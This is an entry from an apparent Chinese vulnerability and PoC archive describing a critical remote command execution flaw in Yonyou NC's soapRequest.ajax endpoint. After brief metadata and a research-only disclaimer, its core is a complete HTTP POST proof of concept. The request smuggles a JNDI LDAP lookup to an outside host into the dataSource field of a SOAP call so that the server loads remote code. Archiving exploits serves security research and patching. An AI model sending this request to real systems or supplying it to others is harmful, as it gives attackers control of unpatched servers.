---
title: 用友NC /soapRequest.ajax 路径存在远程命令执行漏洞
cve: ''
severity: 严重
type: 远程命令执行
vendor: 用友
product: 用友NC
published: '2023-10-08 14:57:50'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/4de8b18a-f57c-489d-9436-50c2d6bce87e
biupoc_url: https://poc.biu.life/ti/FqBX5W8RbJuTR0pnlk1djrcWdVIYq4qBylTBUVX5v6Ngg9CHnmZgkUWqe6Wi2rB8Eei2Uynx1p2S9UyjeSX5WYARNaBG6drjelhBaj728MhHDyIEJoBJZGIe
references:
- https://stack.chaitin.com/poc/detail/3558
- https://cn-sec.com/archives/2140018.html
- https://www.sxcast.edu.cn/uploadfile/ueditor/file/202510/1761869308d5a4ea.pdf
---

# 用友NC /soapRequest.ajax 路径存在远程命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/FqBX5W8RbJuTR0pnlk1djrcWdVIYq4qBylTBUVX5v6Ngg9CHnmZgkUWqe6Wi2rB8Eei2Uynx1p2S9UyjeSX5WYARNaBG6drjelhBaj728MhHDyIEJoBJZGIe) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：远程命令执行
- **影响产品**：用友NC
- **收录日期**：2023-10-08 14:57:50
- **PoC 状态**：Public

## 描述

用友nc soapRequest.ajax 存在命令执行漏洞，攻击者可利用该漏洞获取服务器权限。

## PoC

```http
POST /uapws/soapRequest.ajax HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
Content-Length: 625
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/[REDACTED] Safari/537.36

ws=nc.itf.msgcenter.IMsgCenterWebService&soap=%3c%3fxml%20version%3d%221.0%22%20encoding%3d%22UTF-8%22%3f%3e%3cenv%3aEnvelope%20xmlns%3aenv%3d%22http%3a%2f%2fschemas.xmlsoap.org%2fsoap%2fenvelope%2f%22%20xmlns%3asn%3d%22http%3a%2f%2fmsgcenter.itf.nc%2fIMsgCenterWebService%22%3e%3cenv%3aHeader%2f%3e%3cenv%3aBody%3e%3csn%3auploadAttachment%3e%3cdataSource%3eldap%3a%2f%2fvanecomyhj.iyhc.eu.org%2fTest%3c%2fdataSource%3e%3cmsgtype%3e%3f%3c%2fmsgtype%3e%3cpk_sourcemsg%3e%3f%3c%2fpk_sourcemsg%3e%3cfilename%3e%3f%3c%2ffilename%3e%3cfile%3e%3f%3c%2ffile%3e%3c%2fsn%3auploadAttachment%3e%3c%2fenv%3aBody%3e%3c%2fenv%3aEnvelope%3e
```

独立文件：[`pocs/2023/2023_用友nc-soaprequest-ajax-路径存在远程命令执行漏洞.http`](../../pocs/2023/2023_用友nc-soaprequest-ajax-路径存在远程命令执行漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/4de8b18a-f57c-489d-9436-50c2d6bce87e
- https://stack.chaitin.com/poc/detail/3558
- https://cn-sec.com/archives/2140018.html
- https://www.sxcast.edu.cn/uploadfile/ueditor/file/202510/1761869308d5a4ea.pdf
